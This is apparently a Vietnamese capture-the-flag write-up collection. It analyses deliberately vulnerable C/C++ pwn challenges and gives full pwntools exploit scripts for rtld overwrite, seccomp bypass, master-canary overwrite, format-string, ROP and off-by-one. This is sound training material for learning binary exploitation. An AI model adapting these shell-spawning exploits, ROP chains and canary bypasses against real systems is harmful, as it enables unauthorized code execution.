libc.address = stdout_leak - libc.symbols["_IO_2_1_stdout_"]
# libc.address = stdout_leak - 0x1ea5c0
one_gadget = libc.address + 0x45216

payload = b'A' * 24   # 24 là offset tới biến v5
payload += p64(0)    # ghi đè lại biến v5 = 0
payload += b'B' *8  # saved rbp
payload += p64(one_gadget)[:6]
p.sendafter("MSG: ", payload)
p.interactive()

```
# rtld
## Phân tích challenge
![image](https://hackmd.io/_uploads/ryVuLyAPMl.png)
Bật gần full.
Ta có source:
```cpp=
// gcc -o rtld rtld.c -fPIC -pie

#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>
#include <dlfcn.h>

void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGALRM, alarm_handler);
    alarm(60);
}

void get_shell() {
    system("/bin/sh");
}

int main()
{
    long addr;
    long value; 

    initialize();

    printf("stdout: %p\n", stdout);

    printf("addr: ");
    scanf("%ld", &addr);

    printf("value: ");
    scanf("%ld", &value);

    *(long *)addr = value;
    return 0;
}

```
Ta có chương trình cho phép ta leak ra được địa chỉ libc, còn được ghi đè 8 byte vào địa chỉ tùy ý.Bài có hàm `get_shell` nhưng do không có cách nào leak được exe base( Bị PIE )  bài gợi ý cho ta cách dùng `rtld overwrite`.
## rtld overwrite
Trong Glibc, cấu trúc `_rtld_global` (thuộc thư viện ld.so) quản lý trạng thái của dynamic linker. Cấu trúc này chứa một biến con trỏ hàm là `_dl_rtld_lock_recursive`.
Khi chương trình gọi `exit()` hoặc return từ `main()`, các thao tác dọn dẹp(clean-up) liên quan tới thread sẽ được gọi.
- Luồng thực thi sẽ đi qua cleanup path:
```
main return
→ exit()
→ __run_exit_handlers()
→ _dl_fini()
→ _dl_rtld_lock_recursive(...)
```
Điểm khai thác nằm ở đây , nếu ta có thể ghi đè function pointer `_dl_rtld_lock_recursive` thành địa chỉ của `one_gadget`, thì khi `_dl_fini()` gọi lock routine, chương trình sẽ nhảy vào `one_gadget` thay vì hàm lock hợp lệ.
Tổng quát
 `stdout leak → libc_base → ld_base → _rtld_global → overwrite _dl_rtld_lock_recursive → one_gadget`.
 
 ## Payload
 Đầu tiên lấy địa chỉ libc 
 ```python=
 p.recvuntil("stdout: ")
stdout_leak = int(p.recvline().strip(), 16)
libc_address = stdout_leak - exe.symbols['_IO_2_1_stdout_']
```
Rồi từ đây tính `ld_base` : `ld_base = libc_address + 0x3ca000`
![image](https://hackmd.io/_uploads/HJV38eRPGg.png)
Tính `Tính _rtld_global.` : 
`rtld_global = ld_base + ld.symbols['_rtld_global']`
Tính target `_dl_rtld_lock_recursive`:
`dl_rtld_lock_recursive = rtld_global + 3848`
Full script:
```python=
#!/usr/bin/env python3

from pwn import *

exe = ELF("./rtld_patched")
libc = ELF("./libc-2.23.so")
ld = ELF("./ld-2.23.so")

context.binary = exe
p = process([exe.path])

gdb.attach(p, gdbscript = '''


''')
# p = remote("addr", 1337)

one_gadget = [0x4527a, 0xf03a4,0xf1247]

p.recvuntil("stdout: ")
stdout_leak = int(p.recvline().strip(), 16)
libc_address = stdout_leak - libc.symbols['_IO_2_1_stdout_']

ld_base = libc_address + 0x3ca000
rtld_global = ld_base + ld.symbols['_rtld_global']
dl_rtld_lock_recursive = rtld_global + 3848

one = libc_address + one_gadget[0]
p.sendlineafter("addr: ", str(dl_rtld_lock_recursive).encode())
p.sendlineafter("value: ", str(one).encode())


p.interactive() 

```
# Seccomp
```cpp=
// gcc -o seccomp seccomp.cq
#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <signal.h>
#include <stddef.h>
#include <sys/prctl.h>
#include <linux/seccomp.h>
#include <linux/filter.h>
#include <linux/unistd.h>
#include <linux/audit.h>
#include <sys/mman.h>

int mode = SECCOMP_MODE_STRICT;

void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGALRM, alarm_handler);
    alarm(60);
}

int syscall_filter() {
    #define syscall_nr (offsetof(struct seccomp_data, nr))
    #define arch_nr (offsetof(struct seccomp_data, arch))
    
    /* architecture x86_64 */
    #define REG_SYSCALL REG_RAX
    #define ARCH_NR AUDIT_ARCH_X86_64
    struct sock_filter filter[] = {
        /* Validate architecture. */
        BPF_STMT(BPF_LD+BPF_W+BPF_ABS, arch_nr),
        BPF_JUMP(BPF_JMP+BPF_JEQ+BPF_K, ARCH_NR, 1, 0),
        BPF_STMT(BPF_RET+BPF_K, SECCOMP_RET_KILL),
        /* Get system call number. */
        BPF_STMT(BPF_LD+BPF_W+BPF_ABS, syscall_nr),
        };
    
    struct sock_fprog prog = {
    .len = (unsigned short)(sizeof(filter)/sizeof(filter[0])),
    .filter = filter,
        };
    if ( prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) == -1 ) {
        perror("prctl(PR_SET_NO_NEW_PRIVS)\n");
        return -1;
        }
    
    if ( prctl(PR_SET_SECCOMP, mode, &prog) == -1 ) {
        perror("Seccomp filter error\n");
        return -1;
        }
    return 0;
}


int main(int argc, char* argv[])
{
    void (*sc)();
    unsigned char *shellcode;
    int cnt = 0;
    int idx;
    long addr;
    long value;

    initialize();

    shellcode = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    while(1) {
        printf("1. Read shellcode\n");
        printf("2. Execute shellcode\n");
        printf("3. Write address\n");
        printf("> ");

        scanf("%d", &idx);

        switch(idx) {
            case 1:
                if(cnt != 0) {
                    exit(0);
                }

                syscall_filter();
                printf("shellcode: ");
                read(0, shellcode, 1024);
                cnt++;
                break;
            case 2:
                sc = (void *)shellcode;
                sc();
                break;
            case 3:
                printf("addr: ");
                scanf("%ld", &addr);
                printf("value: ");
                scanf("%ld", addr);
                break;
            default:
                break;
        }
    }
    return 0;
}
```
![image](https://hackmd.io/_uploads/SyDxF-muzl.png)
Chương trình chỉ cho phép chạy các syscall trên.
Tổng quan bài này cho ta nhập shellcode và thực thi nó , còn có chỗ phép ghi tùy ý vào địa chỉ.
## seccomp filter
Ta có : 
```cpp=
int syscall_filter() {
    #define syscall_nr (offsetof(struct seccomp_data, nr))
    #define arch_nr (offsetof(struct seccomp_data, arch))
    
    /* architecture x86_64 */
    #define REG_SYSCALL REG_RAX
    #define ARCH_NR AUDIT_ARCH_X86_64
    struct sock_filter filter[] = {
        /* Validate architecture. */
        BPF_STMT(BPF_LD+BPF_W+BPF_ABS, arch_nr),
        BPF_JUMP(BPF_JMP+BPF_JEQ+BPF_K, ARCH_NR, 1, 0),
        BPF_STMT(BPF_RET+BPF_K, SECCOMP_RET_KILL),
        /* Get system call number. */
        BPF_STMT(BPF_LD+BPF_W+BPF_ABS, syscall_nr),
        };
    
    struct sock_fprog prog = {
    .len = (unsigned short)(sizeof(filter)/sizeof(filter[0])),
    .filter = filter,
        };
    if ( prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) == -1 ) {
        perror("prctl(PR_SET_NO_NEW_PRIVS)\n");
        return -1;
        }
    
    if ( prctl(PR_SET_SECCOMP, mode, &prog) == -1 ) {
        perror("Seccomp filter error\n");
        return -1;
        }
    return 0;
}

```
Hàm syscall_filter() khởi tạo tập luật seccomp thông qua mảng sock_filter:
```cpp=
C
struct sock_filter filter[] = {
    BPF_STMT(BPF_LD+BPF_W+BPF_ABS, arch_nr),
    BPF_JUMP(BPF_JMP+BPF_JEQ+BPF_K, ARCH_NR, 1, 0),
    BPF_STMT(BPF_RET+BPF_K, SECCOMP_RET_KILL),
    BPF_STMT(BPF_LD+BPF_W+BPF_ABS, syscall_nr),
};
```
Theo đặc tả của Berkeley Packet Filter (`BPF`) áp dụng cho `Seccomp`, mọi nhánh thực thi của chương trình `BPF` phải kết thúc bằng một chỉ thị `BPF_RET` (để báo cho kernel biết hành động tiếp theo: ALLOW, KILL, TRAP, v.v.). Mảng `filter` trên kết thúc sau khi nạp số hiệu system call (`syscall_nr`) vào thanh ghi BPF mà không có chỉ thị `BPF_RET` nào đi kèm.
Khi đẩy cấu trúc này xuống kernel qua hàm `prctl()`, bộ kiểm tra nội bộ của `kernel (seccomp_check_filter)` sẽ phân tích tĩnh chương trình `BPF`, phát hiện lỗi thiếu lệnh RET ở cuối luồng, và ngay lập tức từ chối việc áp dụng filter này bằng cách trả về mã lỗi -1 (EINVAL).
=> nói chung là : Chương trình định nghĩa một bộ lọc seccomp tùy chỉnh (mảng filter), nhưng lại quên viết lệnh trả về (BPF_RET) ở dòng cuối cùng. Cấu trúc bộ lọc này không hợp lệ so với tiêu chuẩn của hệ điều hành.
Trong case 1, chương trình gọi hàm thiết lập seccomp nhưng bỏ qua kết quả trả về:
```cpp=
syscall_filter();
printf("shellcode: ");
read(0, shellcode, 1024);
```
Ngay cả khi syscall_filter() thất bại và trả về -1, hàm main() vẫn tiếp tục chạy lệnh read() và cho phép thực thi shellcode ở case 2.
Chương trình sẽ lưu biến check vào 1 biến `mode`.
![image](https://hackmd.io/_uploads/HkRJ3-mdze.png)
![image](https://hackmd.io/_uploads/HyxfhWXuMx.png)
Chương trình có PIE nên sẽ dễ dàng ghi đè.
Ta sẽ thay đổi biến mode này từ 1 (chế độ khóa cứng toàn bộ hệ thống) thành bất kì.
Cơ chế Seccomp và lỗi cấu hình
- Chương trình cấu hình seccomp thông qua biến toàn cục mode và hàm `syscall_filter()`:

- Mặc định, biến toàn cục int `mode = SECCOMP_MODE_STRICT`; (giá trị là 1). Ở chế độ STRICT, kernel được hardcode để chỉ cho phép 4 system calls: read, write, exit, và sigreturn. Các system call khác sẽ ngay lập tức bị ngắt bằng tín hiệu SIGKILL.

- Struct `sock_filter` filter[] được định nghĩa trong hàm `syscall_filter()` không hoàn thiện. Nó chỉ có các lệnh kiểm tra kiến trúc (`arch_nr`) và nạp số hiệu system call (`syscall_nr`), nhưng thiếu chỉ thị trả về quyết định (`BPF_RET`) ở cuối luồng thực thi nhằm xác định system call đó được cho phép (`SECCOMP_RET_ALLOW`) hay bị chặn (`SECCOMP_RET_KILL`).
```python=
#!/usr/bin/env python3

from pwn import *

exe = ELF('seccomp', checksec=False)
# libc = ELF('', checksec=False)
context.binary = exe

context.terminal = ['wt.exe', 'new-tab', 'wsl.exe', '--']


info = lambda msg: log.info(msg)
s = lambda data, proc=None: proc.send(data) if proc else p.send(data)
sa = lambda msg, data, proc=None: proc.sendafter(msg, data) if proc else p.sendafter(msg, data)
sl = lambda data, proc=None: proc.sendline(data) if proc else p.sendline(data)
sla = lambda msg, data, proc=None: proc.sendlineafter(msg, data) if proc else p.sendlineafter(msg, data)
sn = lambda num, proc=None: proc.send(str(num).encode()) if proc else p.send(str(num).encode())
sna = lambda msg, num, proc=None: proc.sendafter(msg, str(num).encode()) if proc else p.sendafter(msg, str(num).encode())
sln = lambda num, proc=None: proc.sendline(str(num).encode()) if proc else p.sendline(str(num).encode())
slna = lambda msg, num, proc=None: proc.sendlineafter(msg, str(num).encode()) if proc else p.sendlineafter(msg, str(num).encode())
def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''


        c
        ''')
        input()


if args.REMOTE:
    p = remote('host3.dreamhack.games', 20115)
else:
    p = process([exe.path])
GDB()


p.sendlineafter(b"> ", b"3")
p.sendlineafter(b"addr: ", str(0x602090).encode())
p.sendlineafter(b"value: ", str(2).encode())

shellcode = asm(shellcraft.amd64.sh())
p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"shellcode: ", shellcode)
p.sendlineafter(b"> ", b"2")


p.interactive()
```
# master_canary
```cpp=
// gcc -o master master.c -pthread
#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>
#include <pthread.h>

char *global_buffer;

void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGALRM, alarm_handler);
    alarm(60);
}

void get_shell() {
    system("/bin/sh");
}

void *thread_routine() {
    char buf[256];

    global_buffer = buf;
}

void read_bytes(char *buf, size_t size) {
    size_t sz = 0;
    size_t idx = 0;
    size_t tmp;

    while (sz < size) {
        tmp = read(0, &buf[idx], 1);
        if (tmp != 1) {
            exit(-1);
        }
        idx += 1;
        sz += 1;
    }
    return;
}

int main(int argc, char *argv[]) {
    size_t size = 0;
    pthread_t thread_t;
    int idx = 0;
    char leave_comment[32];

    initialize();

    while (1) {
        printf("1. Create thread\n");
        printf("2. Input\n");
        printf("3. Exit\n");
        printf("> ");
        scanf("%d", &idx);

        switch (idx) {
            case 1:
                if (pthread_create(&thread_t, NULL, thread_routine, NULL) < 0) {
                    perror("thread create error");
                    exit(0);
                }
                break;
            case 2:
                printf("Size: ");
                scanf("%lu", &size);

                printf("Data: ");
                read_bytes(global_buffer, size);

                printf("Data: %s", global_buffer);
                break;
            case 3:
                printf("Leave comment: ");
                read(0, leave_comment, 1024);
                return 0;
            default:
                printf("Nope\n");
                break;
        }
    }

    return 0;
}
```
![image](https://hackmd.io/_uploads/SJrmGQ4OMe.png)
Chương trình có 3 chức năng , có hàm `get_shell`, có canary.
Tại chức năng 1 , chương trình có chức năng khởi tạo một luồng (thread) mới : `pthread_create(&thread_t, NULL, thread_routine, NULL)`
Trong đó : `thread_routine`: Con trỏ hàm chứa tập lệnh mà thread mới sẽ bắt đầu thực thi ngay khi được khởi chạy.
Ta có bug trong hàm `thread_routine`
```cpp=
void *thread_routine() {
    char buf[256];

    global_buffer = buf;
}
```
Ta có buf là biến local trên stack của thread con, khi hàm này return , stackframe không còn hợp lệ nhưng chương trình vẫn lưu nó trong biến `global_buffer`.
Sau đó menu 2 dùng lại con trỏ này:
```cpp=
read_bytes(global_buffer, size);
printf("Data: %s", global_buffer);
```
Nên về bản chất đây là `dangling stack pointer`: `global_buffer` trỏ tới vùng stack của thread đã kết thúc.
![image](https://hackmd.io/_uploads/ByXPnmEdGe.png)
Case 2 : Chương trình cho nhập size, sau đó gọi read_bytes(global_buffer, size). Quá trình này cho phép ghi dữ liệu với độ dài tùy ý vào vùng nhớ cũ của thread, .
Tại case 3
![image](https://hackmd.io/_uploads/ByWvF7V_zg.png)
`leave_comment` chỉ có 32 byte. Đây là bug chính ,bof .
## Khai thác
Để khai thác bài này , ta sẽ kết hợp cả 3 case trên.
Bước 1 : gọi case 1 để tạo thread, như đã phân tích ở trên , global_buffer trỏ tới vùng stack của thread, Thread stack lại nằm gần TLS của thread .
Bước 2 : gọi case 2 rồi nhập size sao cho ngay sát canary rồi printf sẽ leak được canary, do Canary thật được copy từ TLS: `local canary = *(fs_base + 0x28)`
Bước 3 : case 3 để ret2win.
Triển khai thôi.
![image](https://hackmd.io/_uploads/HkX3L4V_Ge.png)
ta thấy biến `global_buffer` đang trỏ đến:  `0x00007ffff7db0d90` đây chính là địa chỉ của `buf` trên stack của thread con.
Layout:
```
địa chỉ cao
+-------------------------------+
| TLS / TCB của thread con       |
| master canary: fs_base + 0x28  |
+-------------------------------+
| ...                           |
| thread stack                  |
| local canary của thread       |
| saved rbp                     |
| saved rip                     |
| ...                           |
| buf[256]                      |  <-- global_buffer trỏ vào đây
+-------------------------------+
địa chỉ thấp
```
![image](https://hackmd.io/_uploads/H1kTYEN_Ge.png)
Vậy offset từ ` global_buffer` đến `canary` là `0x958`, do canary có byte cuối là null nên ta phải +1 để ghi đè byte cuối canary để in được hết,đến đây thì xong bài.
```python=
#!/usr/bin/env python3

from pwn import *

exe = ELF('master_canary', checksec=False)
context.binary = exe

if args.REMOTE:
    p = remote('host3.dreamhack.games', 15915) 
    offset = 2280 
else:
    p = process([exe.path])
    offset = 0x958 

p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"> ", b"2")
p.sendlineafter(b"Size: ", str(offset + 1).encode()) 
payload_leak = b"A" * (offset + 1)
p.sendafter(b"Data: ", payload_leak)
p.recvuntil(b"Data: ")
p.recvuntil(b"A" * (offset + 1))
canary_leak = u64(b"\x00" + p.recv(7))
log.info(f"Canary leak: {hex(canary_leak)}")

ret = 0x4007e1
get_shell = 0x400a4a
payload_bof = b"A" * 0x28
payload_bof += p64(canary_leak)
payload_bof += p64(0)          # Ghi đè Saved RBP
payload_bof += p64(ret)        # ROP Gadget hỗ trợ Stack Alignment (16-byte)
payload_bof += p64(get_shell)  # Địa chỉ hàm đích

p.sendlineafter(b"> ", b"3")
p.sendafter(b"Leave comment: ", payload_bof)

p.interactive()
```
# cpp_smart_pointer_1
```cpp=
// g++ -o pwn-smart-poiner-1 pwn-smart-pointer-1.cpp -no-pie -std=c++11

#include <iostream>
#include <memory>
#include <csignal>
#include <unistd.h>
#include <cstdio>
#include <cstring>
#include <cstdio>
#include <cstdlib>

char* guest_book = "guestbook\x00";

void alarm_handler(int trash)
{
    std::cout << "TIME OUT" << std::endl;
    exit(-1);
}

void initialize()
{
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);

    signal(SIGALRM, alarm_handler);
    alarm(30);
}

void print_menu(){
    std::cout << "smart pointer system!" << std::endl;
    std::cout << "1. change smart pointer" << std::endl;
    std::cout << "2. delete smart pointer" << std::endl;
    std::cout << "3. test smart pointer" << std::endl;
    std::cout << "4. write guest book" << std::endl;
    std::cout << "5. view guest book" << std::endl;
    std::cout << "6. exit system" << std::endl;
    std::cout << "[*] select : ";
}

void write_guestbook(){
    std::string data;
    std::cout << "write guestbook : ";
    std::cin >> data;
    guest_book = (char *)malloc(data.length() + 1);
    strcpy(guest_book, data.c_str());
}

void view_guestbook(){
    std::cout << "guestbook data: ";
    std::cout << guest_book << std::endl;
}

void apple(){
    std::cout << "Hi im apple!" << std::endl;
}

void banana(){
    std::cout << "Hi im banana!" << std::endl;
}

void mango(){
    std::cout << "Hi im mango!" << std::endl;
}

void getshell(){
    std::cout << "Hi im shell!" << std::endl;
    std::cout << "what? shell?" << std::endl;
    system("/bin/sh");
}

class Smart{
public:
    Smart(){
        fp = apple;
    }
    Smart(const Smart&){
    }

    void change_function(int select){
        if(select == 1){
            fp = apple;
        } else if(select == 2){
            fp = banana;
        } else if(select == 3){
            fp = mango;
        } else {
            fp = apple;
        }
    }
    void (*fp)(void);
};

void change_pointer(std::shared_ptr<Smart> first){
    int selector = 0;
    std::cout << "1. apple\n2. banana\n3. mango" << std::endl;
    std::cout << "select function for smart pointer: ";
    std::cin >> selector;
    (*first).change_function(selector);
    std::cout << std::endl;
}

int main(){
    initialize();
    int selector = 0;
    Smart *smart = new Smart();
    std::shared_ptr<Smart> src_ptr(smart);
    std::shared_ptr<Smart> new_ptr(smart);
    while(1){
        print_menu();
        std::cin >> selector;
        switch(selector){
            case 1:
                std::cout << "Select pointer(1, 2): ";
                std::cin >> selector;
                if(selector == 1){
                    change_pointer(src_ptr);
                } else if(selector == 2){
                    change_pointer(new_ptr);
                }
                break;
            case 2:
                std::cout << "Select pointer(1, 2): ";
                std::cin >> selector;
                if(selector == 1){
                    src_ptr.reset();
                } else if(selector == 2){
                    new_ptr.reset();
                }
                break;
            case 3:
                std::cout << "Select pointer(1, 2): ";
                std::cin >> selector;
                if(selector == 1){
                    (*src_ptr).fp();
                } else if(selector == 2){
                    (*new_ptr).fp();
                }
                break;
            case 4:
                write_guestbook();
                break;
            case 5:
                view_guestbook();
                break;
            case 6:
                return 0;
                break;
            default:
                break;
        }
    }
}
```
Ta có lỗi nằm ở : 
```cpp=
Smart *smart = new Smart();
std::shared_ptr<Smart> src_ptr(smart);
std::shared_ptr<Smart> new_ptr(smart);
```
Thay vì sử dụng copy constructor (ví dụ: `std::shared_ptr<Smart> new_ptr = src_ptr;)` để chia sẻ chung một control block và tăng reference count, mã nguồn lại khởi tạo `new_ptr` trực tiếp từ biến smart.
Nhưng code hiện tại tạo ra 2 control block khác nhau:
```
src_ptr  ---> Smart object
new_ptr  ---> Smart object
```
Cả hai đều nghĩ rằng mình là chủ sở hữu duy nhất của Smart. 
DO đó ghi chọn: `std::cout << "2. delete smart pointer" << std::endl;`
thì `src_ptr.reset()` sẽ delete smart.
Nhưng `new_ptr` vẫn còn giữ con trỏ trỏ vào vùng nhớ đó.
Vậy ta có: `new_ptr ---> vùng nhớ đã free`
Đây là Use-After-Free.
Ta có class `Smart` có 1 field là  `void (*fp)(void);` chiếm 8 byte bộ nhớ
```cpp=
class Smart{
public:
    void (*fp)(void);
};
```
![image](https://hackmd.io/_uploads/r185Q5cuMe.png)
Khi chọn menu3: `(*new_ptr).fp();`
chương trình lấy 8 byte đầu của object rồi gọi như function pointer.
Nếu ta làm cho vùng nhớ của object bị realloc bởi `write_guestbook()`, ta có thể ghi data đè lên fp.
```cpp=
void write_guestbook(){
    std::string data;
    std::cout << "write guestbook : ";
    std::cin >> data;
    guest_book = (char *)malloc(data.length() + 1);
    strcpy(guest_book, data.c_str());
}
```
# master canary 
```cpp=
// Name: mc_thread.c
// Compile: gcc -o mc_thread mc_thread.c -pthread -no-pie
#include <pthread.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void giveshell() { execve("/bin/sh", 0, 0); }
void init() {
  setvbuf(stdin, 0, 2, 0);
  setvbuf(stdout, 0, 2, 0);
}

void read_bytes(char *buf, int size) {
  int i;

  for (i = 0; i < size; i++)
    if (read(0, buf + i*8, 8) < 8)
      return;
}

void thread_routine() {
  char buf[256];
  int size = 0;
  printf("Size: ");
  scanf("%d", &size);
  printf("Data: ");
  read_bytes(buf, size);
}

int main() {
  pthread_t thread_t;

  init();

  if (pthread_create(&thread_t, NULL, (void *)thread_routine, NULL) < 0) {
    perror("thread create error:");
    exit(0);
  }
  pthread_join(thread_t, 0);
  return 0;
}

```
Chương trình sử dụng `pthread_create` để tạo luồng xử lý mới thông qua hàm `thread_routine.`, có hàm get-shell.
Checksec:
![image](https://hackmd.io/_uploads/HJ_zggyFMx.png)
Có lỗi bof , bài cho phép ta nhập size bất kì.
## bypass canary
Trong môi trường đa luồng (multi-thread) trên Linux (sử dụng pthreads), stack canary được sao chép từ giá trị Master Canary nằm trong vùng nhớ Thread Local Storage (TLS) tại thanh ghi `fs:0x28`.
Khi return , chương trình sẽ xor giữa canary trên stack và master canary , giống nhau sẽ bằng 0 và chạy tiếp.
Do cho phép nhập vào không giới hạn , ta sẽ ghi đè cả 2 giá trị này = nhau luôn.
-Trong chương trình đa luồng (`pthread_create`):
Khi một luồng mới được tạo, hàm `pthread` cấp phát một vùng nhớ liên tục (thông qua hệ thống gọi mmap) để chứa cả `Thread Stack (vùng stack của luồng đó)` và `Thread Local Storage (TLS)` chứa `Master Canary` (fs:0x28). Do vị trí của Stack và TLS nằm trong cùng một khối bộ nhớ được cấp phát và cách nhau một khoảng cố định, việc thực hiện ghi tràn bộ đệm (buffer overflow) với kích thước đủ lớn (0x950 byte) cho phép dữ liệu ghi tuần tự qua các vùng nhớ, vượt qua stack và vươn tới vùng TLS để ghi đè trực tiếp lên Master Canary.
Ta sẽ cần cả lưu ý sửa lại fs_base thành các vùng ghi được do nếu ghi đè các vùng này sẽ gây lỗi 
## khai thác
```python=
#!/usr/bin/env python3

from pwn import *

exe = ELF("./mc_thread_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

# libc = ELF('', checksec=False)
context.binary = exe

context.terminal = ['wt.exe', 'new-tab', 'wsl.exe', '--']


info = lambda msg: log.info(msg)
s = lambda data, proc=None: proc.send(data) if proc else p.send(data)
sa = lambda msg, data, proc=None: proc.sendafter(msg, data) if proc else p.sendafter(msg, data)
sl = lambda data, proc=None: proc.sendline(data) if proc else p.sendline(data)
sla = lambda msg, data, proc=None: proc.sendlineafter(msg, data) if proc else p.sendlineafter(msg, data)
sn = lambda num, proc=None: proc.send(str(num).encode()) if proc else p.send(str(num).encode())
sna = lambda msg, num, proc=None: proc.sendafter(msg, str(num).encode()) if proc else p.sendafter(msg, str(num).encode())
sln = lambda num, proc=None: proc.sendline(str(num).encode()) if proc else p.sendline(str(num).encode())
slna = lambda msg, num, proc=None: proc.sendlineafter(msg, str(num).encode()) if proc else p.sendlineafter(msg, str(num).encode())
def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''
        b*0x0000000000401396

        c
        ''')
        input()


if args.REMOTE:
    p = remote('host3.dreamhack.games',  20804)
else:
    p = process([exe.path])
GDB()


safe_ptr = 0x404000   # phải 

giveshell =  0x401256
payload = b"A"* 0x108
payload += b"A"*8    # canary
payload += b"B"*8    # rbp
payload += p64(giveshell)

# buf + 0x900 là fs_base

payload = payload.ljust(0x900, b"C")

# fake TLS/TCB header
payload += p64(safe_ptr)             # fs:0x00
payload += p64(0)                    # fs:0x08
payload += p64(safe_ptr)             # fs:0x10
payload += p64(0)                    # fs:0x18
payload += p64(0)  
payload += b"A" *8

p.sendlineafter(b"Size: ", str(len(payload) // 8).encode())
p.sendafter(b"Data: ", payload)

p.interactive()
```
# Format string bug
![image](https://hackmd.io/_uploads/rkWJHXIjMx.png)
Ta có lỗi fmt, cần thay đổi biến changeme
![image](https://hackmd.io/_uploads/rJrZS78jze.png)
Do bài có bật pie nên cần leak địa chỉ .
```python=

p.send("%15$p")
leak = int(p.recvline(), 16)
print(hex(leak))

exe_base = leak - exe.symbols['main']
changeme = exe_base + exe.symbols['changeme']

payload = b"%1337c%8$hn"
payload = payload.ljust(0x10, b"A")
payload += p64(changeme)

p.send(payload)
```
# rop
![image](https://hackmd.io/_uploads/SJxX-U8ifg.png)
```python=

p.sendafter(b"Buf:", b"A" * (0x38+1))
p.recvuntil(b"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA")
canary = u64(b"\x00" + p.recv(7))
print(hex(canary))

pop_rdi = 0x0000000000400853
pop_rsi_r15 = 0x0000000000400851

payload = flat(
    b"A" *0x38, 
    p64(canary),
    p64(0),
    p64(pop_rdi),
    p64(exe.got["puts"]),
    p64(exe.plt["puts"]),
    p64(exe.sym["main"])
)

sla(b"Buf: ", payload)

libc_leak = u64(p.recv(6).ljust(8, b'\x00'))
libc_base = libc_leak - 0x80ed0
libc.address = libc_base
system = libc_base + 0x50d60

print(hex(libc_leak))

sla(b"Buf: ", b"hehe")

bin_sh  = next(libc.search(b"/bin/sh"))
ret= 0x0000000000400596


payload = flat(
    b"A" * 0x38,
    p64(canary),
    p64(0),
    p64(ret),
    p64(pop_rdi),
    p64(bin_sh),
    p64(system)

)

sla(b"Buf: ", payload)

p.interactive()

```
# Sea of Stack
![image](https://hackmd.io/_uploads/SkXkgyY3fl.png)
![image](https://hackmd.io/_uploads/HknAI2u2ze.png)
![image](https://hackmd.io/_uploads/BJyyD3u2fx.png)
Ở đây ta có `Arbitrary Memory Write` :`*s1_ = s1__1`. cho phép ghi giá trị bất kì vào địa chỉ chỉ định.
Ở hàm `unsafe_func` là bof .
Bài không có hàm `win` nên ta sẽ phải tự gọi system.
Ở đây ta không thể gọi `unsafe_func` để rop luôn do nó sẽ gây `SEGFAULT` vì vùng stack quá bé nên ta sẽ cần tìm cách mở rộng stack trước khi gọi hàm, với `aww` ta sẽ thay đổi hàm `safe()` thành `main` , như vậy gọi number = 1 nhiều lần 1 frame `main` mới được tạo ra => kích thước stack được tăng lên.
```python=
sa(b"> ", b"Decision2Solve\x00\x00")
p.send(p64(0x404010))         # safe
p.send(p64(0x401446)[:6])         # main

# mở rộng stack
for _ in range(0x400):
    sla(b"> ", b"1")
    sa(b"> ", b"A"*14 + b"\x00\n")

sla(b"> ", b"2")   # call unsafe

pop_rdi_pop_rbp = 0x000000000040129b
ret = 0x40101a
payload = b"A" * 0x28
payload += p64(pop_rdi_pop_rbp)
payload += p64(elf.got.puts)
payload += p64(0)
payload += p64(elf.plt.puts)
payload += p64(0x401426)   # unsafe
payload = payload.ljust(0x10000, b"\x00")
p.send(payload)


leak = u64(p.recvline()[:-1].ljust(8,b"\x00"))
libc_base = leak - libc.symbols.puts
libc.address = libc_base
system_addr = libc.symbols.system
bin_sh = next(libc.search(b"/bin/sh"))
print("libc base: ", hex(libc_base))

payload = flat(
    b"A" * 0x28,
    p64(pop_rdi_pop_rbp),
    p64(bin_sh),
    p64(0),
    p64(ret),
    
    p64(system_addr)
)

payload = payload.ljust(0x10000, b"\x00")
p.send(payload)
p.interactive()
```
# off_byte_one
```cpp=
#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>
#include <string.h>

char cp_name[256];

void get_shell()
{
    system("/bin/sh");
}

void alarm_handler()
{
    puts("TIME OUT");
    exit(-1);
}

void initialize()
{
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);

    signal(SIGALRM, alarm_handler);
    alarm(30);
}

int cpy()
{
    char real_name[256];
    strcpy(real_name, cp_name);
    return 0;
}

int main()
{
    initialize();
    printf("Name: ");
    read(0, cp_name, sizeof(cp_name));

    cpy();

    printf("Name: %s", cp_name);

    return 0;
}

```
![image](https://hackmd.io/_uploads/rJHafWHpze.png)
```python=

#!/usr/bin/env python3
from pwn import *

exe = ELF("./off_by_one_000", checksec=False)
context.binary = exe

p = process(exe.path)

get_shell = 0x080485db

payload = p32(get_shell) * 64
p.sendafter(b"Name: ", payload)
p.interactive()

```